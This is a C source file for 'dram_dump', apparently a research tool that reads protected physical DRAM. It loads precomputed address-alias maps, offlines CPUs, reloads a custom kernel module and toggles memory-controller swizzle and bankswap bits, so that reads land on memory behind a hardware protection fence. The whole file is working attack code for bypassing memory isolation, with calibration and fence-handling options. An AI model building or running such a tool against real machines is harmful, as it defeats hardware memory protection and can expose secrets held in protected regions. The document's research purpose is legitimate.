/* Bulk-read a protected DRAM range through one or more precomputed alias maps,
 * or (--plain) directly with no map for the "before" view.
 *
 * Usage: dram_dump [opts] --protected-pa <pa> --length <n> {--map <file>... | --plain}
 *
 *   -s, --protected-pa <pa>  starting physical address in the normal
 *                 (protected) view (hex with 0x, or decimal)
 *   -l, --length <n>  number of bytes to dump; must be a multiple of 4
 *   --map <file>  an alias map (analysis/unspaghettify.py --save-map).  Repeat
 *                 --map to union coverage: each dword uses the first-listed map
 *                 that reaches it — a single run can union coverage across
 *                 (swizzle, bankswap) combinations that each leave different
 *                 addresses unreachable.
 *
 * Output: raw bytes to stdout, status/warnings to stderr.
 *
 * Workflow:
 *   1. Load every <map_file> and refuse to start if any two disagree on the
 *      hardware they describe (bits / MMIO hole).
 *   2. Calibrate each loaded map against the live hardware (unless
 *      --dangerously-skip-calibration); any failure aborts before reading.
 *   3. For each dword in [protected_pa, protected_pa + length): pick the
 *      first-listed map that can reach it through an alias OUTSIDE the fenced
 *      window and issue one DRAM_RW READ through the predicted alias under
 *      that map's do_swizzle / do_bankswap.  An alias that lands back inside
 *      the fenced window (by default the dump range itself, widened by
 *      --fenced-range) reaches no real data — the toggled read just hits the
 *      fence and returns its fill — so it is discarded unless
 *      --allow-fenced-alias is given.  Dwords no loaded map reaches, and dwords
 *      reachable only through a discarded fenced alias, are written as 0xff so
 *      stdout stays byte-aligned with the requested range.
 *
 * z3 is not on the read path. The expensive solve happens once offline in
 * unspaghettify.py; this tool only does linear algebra over GF(2).  All the
 * shared machinery (map parsing, GF(2) inverse, calibration, multi-map
 * dispatch) lives in alias_map.h and is used by dram_poke too.
 */

#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <time.h>
#include <getopt.h>
#include <sys/ioctl.h>
#include <sys/time.h>
#include "alias_map.h"
#include "cpu_offline.h"
#include "module_load.h"
#include "args.h"

#define HOLE_FILL  0xffffffffu
#define MAX_MAPS   16

enum {
    OPT_DANGEROUSLY_SKIP_CALIBRATION = 256,
    OPT_CALIBRATE_PA,
    OPT_DRY_RUN,
    OPT_MAP,
    OPT_IGNORE_FW_MISMATCH,
    OPT_FENCED_RANGE,
    OPT_ALLOW_FENCED_ALIAS,
    OPT_PLAIN,
};

static void usage(FILE *out, const char *prog)
{
    fprintf(out,
        "usage: %s [--dangerously-skip-calibration] [--calibrate-pa <pa>] [--dry-run]\n"
        "               --protected-pa <pa> --length <n> --map <file> [--map <file>]...\n"
        "\n"
        "  -s, --protected-pa <pa>\n"
        "                         starting physical address in the normal view\n"
        "  -l, --length <n>       number of bytes to dump (multiple of 4)\n"
        "  --map <file>           alias map to dump through; repeat to union maps\n"
        "  --dangerously-skip-calibration\n"
        "                         skip the pre-dump live-map sanity check\n"
        "  --calibrate-pa <addr>  normal-mode PA to use for the sanity check\n"
        "                         (briefly written, then restored).  If omitted,\n"
        "                         dram_dump asks the kernel module for its\n"
        "                         scratch region and auto-picks a safe PA from\n"
        "                         within it.\n"
        "  --dry-run              run calibration on every --map and exit\n"
        "                         without dumping any DRAM.  --protected-pa and\n"
        "                         --length are still parsed but ignored.\n"
        "  --ignore-fw-mismatch   load maps even if their fw_* fingerprint\n"
        "                         disagrees with the live D18F2x* registers.\n"
        "                         For research only — the dump will silently\n"
        "                         land at the wrong DRAM cells if the\n"
        "                         fingerprint is wrong.\n"
        "  --fenced-range <lo>,<hi>\n"
        "                         treat an alias landing in [lo,hi) as not\n"
        "                         reaching its target, in addition to the dump\n"
        "                         range itself.  Use when the protected carveout\n"
        "                         is larger than the bytes you are dumping, so an\n"
        "                         alias landing elsewhere inside it is still\n"
        "                         discarded.  hex (0x..) or decimal.\n"
        "  --allow-fenced-alias   do not discard fenced aliases; read through\n"
        "                         them anyway.  Such reads hit the fence and\n"
        "                         usually return its fill (0x%08x), but a\n"
        "                         non-fenced alias is still preferred when one\n"
        "                         exists.\n"
        "  --plain                no map, no DCT modification: read each PA\n"
        "                         directly (no swizzle/bankswap toggle) and emit\n"
        "                         it.  A protected page reads back as its fill\n"
        "                         (all 0xff); a page the driver cannot map is a\n"
        "                         0xff hole.  The 'before' view of a protected\n"
        "                         region, with no trick applied.  Excludes --map.\n"
        "  -h, --help             show this help and exit\n"
        "\n"
        "  Pass --map multiple times to union their coverage: each dword is\n"
        "  reached via the first-listed map that reaches it through an alias\n"
        "  OUTSIDE the fenced window.  An alias that lands back inside the\n"
        "  fenced window reaches no real data (the toggled read just re-reads\n"
        "  the fence), so by default it is discarded and the dword is written\n"
        "  as 0xff like any other hole.  All maps must describe the same\n"
        "  hardware (same bit width, same MMIO hole).\n",
        prog, HOLE_FILL);
}

int main(int argc, char **argv)
{
    struct alias_map maps[MAX_MAPS];
    const char *map_paths[MAX_MAPS] = {0};
    int n_maps = 0;
    uint64_t per_map_count[MAX_MAPS] = {0};
    uint64_t pa_start = 0, length = 0, pa, end;
    int pa_set = 0, length_set = 0;
    int handle;
    dram_req_t req;
    uint64_t holes = 0;
    uint64_t fenced_rejected = 0, fenced_used = 0;
    int do_calibrate = 1;
    int dry_run = 0;
    int ignore_fw_mismatch = 0;
    int allow_fenced = 0;
    int plain = 0;
    int fenced_range_set = 0;
    uint64_t fenced_lo = 0, fenced_hi = 0;
    struct fence_window fence;
    uint64_t calibrate_pa = 0;
    int calibrate_pa_set = 0;
    int opt, m;
    struct timeval now;
    struct fw_state fw;
    static const struct option long_opts[] = {
        {"protected-pa",                 required_argument, 0, 's'},
        {"length",                       required_argument, 0, 'l'},
        {"map",                          required_argument, 0, OPT_MAP},
        {"dangerously-skip-calibration", no_argument,       0, OPT_DANGEROUSLY_SKIP_CALIBRATION},
        {"calibrate-pa",                 required_argument, 0, OPT_CALIBRATE_PA},
        {"dry-run",                      no_argument,       0, OPT_DRY_RUN},
        {"ignore-fw-mismatch",           no_argument,       0, OPT_IGNORE_FW_MISMATCH},
        {"fenced-range",                 required_argument, 0, OPT_FENCED_RANGE},
        {"allow-fenced-alias",           no_argument,       0, OPT_ALLOW_FENCED_ALIAS},
        {"plain",                        no_argument,       0, OPT_PLAIN},
        {"help",                         no_argument,       0, 'h'},
        {0, 0, 0, 0}
    };

    while ((opt = getopt_long(argc, argv, "hs:l:", long_opts, NULL)) != -1) {
        switch (opt) {
        case 'h':
            usage(stdout, argv[0]);
            return 0;
        case 's':
            if (parse_u64(optarg, &pa_start) < 0) {
                fprintf(stderr, "%s: bad --protected-pa: %s\n", argv[0], optarg);
                return 1;
            }
            pa_set = 1;
            break;
        case 'l':
            if (parse_u64(optarg, &length) < 0) {
                fprintf(stderr, "%s: bad --length: %s\n", argv[0], optarg);
                return 1;
            }
            length_set = 1;
            break;
        case OPT_MAP:
            if (n_maps >= MAX_MAPS) {
                fprintf(stderr, "%s: too many --map files (max %d)\n", argv[0], MAX_MAPS);
                return 1;
            }
            map_paths[n_maps++] = optarg;
            break;
        case OPT_DANGEROUSLY_SKIP_CALIBRATION:
            do_calibrate = 0;
            break;
        case OPT_CALIBRATE_PA:
            if (parse_u64(optarg, &calibrate_pa) < 0) {
                fprintf(stderr, "%s: bad --calibrate-pa: %s\n", argv[0], optarg);
                return 1;
            }
            calibrate_pa_set = 1;
            break;
        case OPT_DRY_RUN:
            dry_run = 1;
            break;
        case OPT_IGNORE_FW_MISMATCH:
            ignore_fw_mismatch = 1;
            break;
        case OPT_FENCED_RANGE: {
            const char *comma = strchr(optarg, ',');
            char lobuf[64];
            size_t lolen;
            if (!comma) {
                fprintf(stderr, "%s: --fenced-range wants <lo>,<hi>: %s\n",
                        argv[0], optarg);
                return 1;
            }
            lolen = (size_t)(comma - optarg);
            if (lolen == 0 || lolen >= sizeof(lobuf)) {
                fprintf(stderr, "%s: bad --fenced-range <lo>: %s\n", argv[0], optarg);
                return 1;
            }
            memcpy(lobuf, optarg, lolen);
            lobuf[lolen] = '\0';
            if (parse_u64(lobuf, &fenced_lo) < 0 || parse_u64(comma + 1, &fenced_hi) < 0) {
                fprintf(stderr, "%s: bad --fenced-range value: %s\n", argv[0], optarg);
                return 1;
            }
            if (fenced_lo >= fenced_hi) {
                fprintf(stderr, "%s: --fenced-range lo (0x%llx) must be < hi (0x%llx)\n",
                        argv[0], (unsigned long long)fenced_lo,
                        (unsigned long long)fenced_hi);
                return 1;
            }
            fenced_range_set = 1;
            break;
        }
        case OPT_ALLOW_FENCED_ALIAS:
            allow_fenced = 1;
            break;
        case OPT_PLAIN:
            plain = 1;
            break;
        case '?':
        default:
            usage(stderr, argv[0]);
            return 1;
        }
    }

    if (optind != argc) {
        fprintf(stderr, "%s: unexpected argument: %s\n", argv[0], argv[optind]);
        usage(stderr, argv[0]);
        return 1;
    }
    if (dry_run && !do_calibrate) {
        fprintf(stderr,
                "--dry-run and --dangerously-skip-calibration are mutually exclusive\n");
        return 1;
    }
    if (!pa_set || !length_set) {
        fprintf(stderr, "%s: --protected-pa and --length are required\n", argv[0]);
        usage(stderr, argv[0]);
        return 1;
    }
    if (plain) {
        if (n_maps) {
            fprintf(stderr,
                    "%s: --plain reads with no DCT toggle and takes no --map\n",
                    argv[0]);
            return 1;
        }
        if (dry_run) {
            fprintf(stderr, "%s: --plain has no map to calibrate; drop --dry-run\n",
                    argv[0]);
            return 1;
        }
    } else if (n_maps < 1) {
        fprintf(stderr,
                "%s: need at least one --map, or --plain to read with no DCT "
                "modification\n",
                argv[0]);
        usage(stderr, argv[0]);
        return 1;
    }

    gettimeofday(&now, NULL);
    srand((unsigned int)(now.tv_sec * 1000 + now.tv_usec / 1000) ^ (unsigned int)getpid());

    if (pa_start & (DWORD - 1)) {
        fprintf(stderr, "protected_pa 0x%llx must be 4-byte aligned\n",
                (unsigned long long)pa_start);
        return 1;
    }
    if (length & (DWORD - 1)) {
        fprintf(stderr, "length %llu must be a multiple of 4\n",
                (unsigned long long)length);
        return 1;
    }
    if (!dry_run && length == 0) return 0;

    /*
     * --plain: the "before" view.  No map, no alias, no DCT toggle - just read
     * each PA directly.  A protected page the hardware walls off reads back as
     * its fill (0xffffffff); a page the driver can't map at all is emitted as a
     * 0xff hole so stdout stays byte-aligned.  No calibration, no fence logic.
     */
    if (plain) {
        offline_secondary_cpus();
        reload_spaghettify_module();
        handle = open("/dev/spaghettify", O_RDWR);
        if (handle < 0) {
            perror("/dev/spaghettify");
            return 1;
        }
        end = pa_start + length;
        fprintf(stderr,
                "plain: no map, no DCT toggle - reading each PA directly "
                "(a protected/unmappable dword reads back as 0x%08x)\n",
                HOLE_FILL);
        for (pa = pa_start; pa < end; pa += DWORD) {
            uint32_t value = HOLE_FILL;
            memset(&req, 0, sizeof(req));
            req.pa          = pa;
            req.rw          = DRAM_RW_READ;
            req.do_swizzle  = 0;
            req.do_bankswap = 0;
            if (ioctl(handle, DRAM_RW, &req) < 0) {
                fprintf(stderr, "ioctl DRAM_RW failed at pa 0x%llx: %s\n",
                        (unsigned long long)pa, strerror(errno));
                close(handle);
                return 1;
            }
            if (req.failed) {
                holes++;
                if (holes <= 8 || (holes & (holes - 1)) == 0)
                    fprintf(stderr,
                            "warning: pa 0x%llx not mappable; filled 0x%08x "
                            "(hole #%llu)\n",
                            (unsigned long long)pa, HOLE_FILL,
                            (unsigned long long)holes);
            } else {
                value = req.value;
            }
            if (fwrite(&value, sizeof(value), 1, stdout) != 1) {
                perror("fwrite");
                close(handle);
                return 1;
            }
        }
        fflush(stdout);
        close(handle);
        fprintf(stderr, "done: %llu dwords read plain",
                (unsigned long long)(length / DWORD - holes));
        if (holes)
            fprintf(stderr, ", %llu unmappable (filled 0x%08x)",
                    (unsigned long long)holes, HOLE_FILL);
        fprintf(stderr, "\n");
        return 0;
    }

    for (m = 0; m < n_maps; m++) {
        if (load_map(map_paths[m], &maps[m]) < 0)
            return 1;
        fprintf(stderr,
                "loaded map[%d] (%s): bits=%d fw=(s%d,b%d) at=(s%d,b%d) "
                "mmio_hole=[0x%llx,0x%llx)\n",
                m, map_paths[m], maps[m].bits,
                maps[m].fw_swizzle, maps[m].fw_bankswap,
                maps[m].at_swizzle, maps[m].at_bankswap,
                (unsigned long long)maps[m].mmio_hole_start,
                (unsigned long long)(maps[m].mmio_hole_start + maps[m].mmio_hole_size));
        if (m > 0 && !maps_compatible(&maps[0], &maps[m],
                                      map_paths[0], map_paths[m]))
            return 1;
    }

    offline_secondary_cpus();
    reload_spaghettify_module();

    handle = open("/dev/spaghettify", O_RDWR);
    if (handle < 0) {
        perror("/dev/spaghettify");
        return 1;
    }

    if (read_fw_state(handle, &fw) < 0) {
        close(handle);
        return 1;
    }
    fprintf(stderr,
            "live fw: D18F2x94[22]=%d D18F2xA8[20]=%d D18F2x80=0x%08x\n",
            fw.swizzle, fw.bankswap, fw.bank_addr_map);
    for (m = 0; m < n_maps; m++) {
        if (!map_matches_fw(&maps[m], &fw, map_paths[m])) {
            if (!ignore_fw_mismatch) {
                fprintf(stderr,
                        "aborting: map[%d] (%s) fingerprint disagrees with "
                        "live hardware (pass --ignore-fw-mismatch to override)\n",
                        m, map_paths[m]);
                close(handle);
                return 1;
            }
            fprintf(stderr,
                    "warning: continuing past fw mismatch on map[%d] (%s) "
                    "due to --ignore-fw-mismatch\n",
                    m, map_paths[m]);
        }
    }

    if (do_calibrate) {
        for (m = 0; m < n_maps; m++) {
            if (n_maps > 1)
                fprintf(stderr, "calibrate: map[%d] (%s)\n", m, map_paths[m]);
            if (run_calibration(handle, &maps[m], &fw,
                                calibrate_pa, calibrate_pa_set) < 0) {
                fprintf(stderr,
                        "aborting before dump: calibration failed on map[%d] (%s)\n",
                        m, map_paths[m]);
                close(handle);
                return 1;
            }
        }
    } else {
        fprintf(stderr, "calibrate: skipped (--dangerously-skip-calibration)\n");
    }

    if (dry_run) {
        fprintf(stderr, "dry run: calibration succeeded for %d map(s); exiting\n",
                n_maps);
        close(handle);
        return 0;
    }

    end = pa_start + length;
    fence.lo = pa_start;
    fence.hi = end;
    fence.extra_set = fenced_range_set;
    fence.extra_lo  = fenced_lo;
    fence.extra_hi  = fenced_hi;

    if (allow_fenced) {
        fprintf(stderr,
                "fence: --allow-fenced-alias set; fenced aliases are read anyway "
                "(a non-fenced alias is still preferred when one exists)\n");
    } else {
        fprintf(stderr,
                "fence: discarding aliases that land in the dump range "
                "[0x%llx,0x%llx)",
                (unsigned long long)pa_start, (unsigned long long)end);
        if (fenced_range_set)
            fprintf(stderr, " or in --fenced-range [0x%llx,0x%llx)",
                    (unsigned long long)fenced_lo, (unsigned long long)fenced_hi);
        fprintf(stderr, "\n");
    }

    for (pa = pa_start; pa < end; pa += DWORD) {
        uint32_t value = HOLE_FILL;
        uint64_t alias_pa = 0;
        int chosen = -1;
        enum reach_status st = pick_map_fenced(maps, n_maps, pa, &fence,
                                               &chosen, &alias_pa);

        if (st == REACH_FENCED && !allow_fenced) {
            /* reachable only through a fenced alias; discarded as a hole */
            fenced_rejected++;
            if (fenced_rejected <= 8 ||
                (fenced_rejected & (fenced_rejected - 1)) == 0)
                fprintf(stderr,
                        "warning: pa 0x%llx reachable only via fenced alias "
                        "0x%llx (map[%d]); discarded as hole (#%llu) — pass "
                        "--allow-fenced-alias to read it anyway\n",
                        (unsigned long long)pa, (unsigned long long)alias_pa,
                        chosen, (unsigned long long)fenced_rejected);
        } else if (st == REACH_NONE) {
            holes++;
            if (holes <= 8 || (holes & (holes - 1)) == 0)
                fprintf(stderr, "warning: no alias for pa 0x%llx (hole #%llu)\n",
                        (unsigned long long)pa, (unsigned long long)holes);
        } else {
            if (st == REACH_FENCED) {
                fenced_used++;
                if (fenced_used <= 8 ||
                    (fenced_used & (fenced_used - 1)) == 0)
                    fprintf(stderr,
                            "warning: pa 0x%llx reachable only via fenced alias "
                            "0x%llx (map[%d]); reading anyway "
                            "(--allow-fenced-alias, #%llu)\n",
                            (unsigned long long)pa, (unsigned long long)alias_pa,
                            chosen, (unsigned long long)fenced_used);
            }
            memset(&req, 0, sizeof(req));
            req.pa          = alias_pa;
            req.rw          = DRAM_RW_READ;
            fill_req_toggles(&req, &maps[chosen], &fw);

            if (ioctl(handle, DRAM_RW, &req) < 0) {
                fprintf(stderr,
                        "ioctl DRAM_RW failed at pa 0x%llx (alias 0x%llx, map[%d]): %s\n",
                        (unsigned long long)pa, (unsigned long long)alias_pa,
                        chosen, strerror(errno));
                close(handle);
                return 1;
            }
            if (req.failed) {
                fprintf(stderr,
                        "driver failed to map alias 0x%llx for pa 0x%llx (map[%d])\n",
                        (unsigned long long)alias_pa, (unsigned long long)pa, chosen);
                close(handle);
                return 1;
            }
            value = req.value;
            per_map_count[chosen]++;
        }

        if (fwrite(&value, sizeof(value), 1, stdout) != 1) {
            perror("fwrite");
            close(handle);
            return 1;
        }
    }

    fflush(stdout);
    close(handle);

    {
        uint64_t unreachable = holes + fenced_rejected;

        if (n_maps == 1) {
            if (unreachable)
                fprintf(stderr,
                        "done: %llu of %llu dwords were unreachable (filled with 0x%08x)\n",
                        (unsigned long long)unreachable,
                        (unsigned long long)(length / DWORD),
                        HOLE_FILL);
            else
                fprintf(stderr, "done: %llu dwords read\n",
                        (unsigned long long)(length / DWORD));
        } else {
            fprintf(stderr, "done:\n");
            for (m = 0; m < n_maps; m++)
                fprintf(stderr, "  %llu dwords via map[%d] (%s)\n",
                        (unsigned long long)per_map_count[m], m, map_paths[m]);
            if (unreachable)
                fprintf(stderr, "  %llu unreachable (filled with 0x%08x)\n",
                        (unsigned long long)unreachable, HOLE_FILL);
        }

        if (fenced_rejected)
            fprintf(stderr,
                    "note: %llu of those were reachable only through a fenced alias "
                    "and were discarded; pass --allow-fenced-alias to read them "
                    "(they will most likely return the fence fill 0x%08x)\n",
                    (unsigned long long)fenced_rejected, HOLE_FILL);
        if (fenced_used)
            fprintf(stderr,
                    "note: %llu dwords were read through a fenced alias "
                    "(--allow-fenced-alias); those values are most likely the "
                    "fence fill, not real data\n",
                    (unsigned long long)fenced_used);
    }
    return 0;
}
